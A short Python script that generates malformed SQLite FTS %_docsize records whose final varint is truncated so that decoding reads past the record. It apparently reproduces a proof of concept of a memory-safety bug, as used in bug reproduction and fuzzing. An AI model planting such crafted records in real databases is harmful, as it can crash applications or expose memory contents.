#!/usr/bin/env python3
"""mkrec.py <N> [last_hex] - build a 135-column %_docsize record of total length N
whose last varint is truncated.

The first 134 varints consume N-len(last) bytes (lengths 1..9 each: 0x80..0x80 0x00
for multi-byte), then the last varint starts and runs into the bytes after the
record.  Default last bytes: 0x80 0x80 (varint of column 134 starts 2 bytes before
the end, like the forum PoC's 1207*0x80 + 0x80).  N must satisfy
134+len(last) <= N <= 1206+len(last).
"""
import sys

def varint_len(k):
    if k == 1:
        return bytes([0x01])
    return bytes([0x80] * (k - 1) + [0x00])

def build(N, last=bytes([0x80, 0x80])):
    need = N - len(last)
    if need < 134 or need > 134 * 9:
        raise ValueError("N out of range")
    lens = [1] * 134
    extra = need - 134
    i = 0
    while extra > 0 and i < 134:
        add = min(8, extra)
        lens[i] += add
        extra -= add
        i += 1
    out = b"".join(varint_len(k) for k in lens) + last
    assert len(out) == N, (len(out), N)
    return out.hex()

if __name__ == "__main__":
    N = int(sys.argv[1])
    last = bytes.fromhex(sys.argv[2]) if len(sys.argv) > 2 else bytes([0x80, 0x80])
    print(build(N, last))
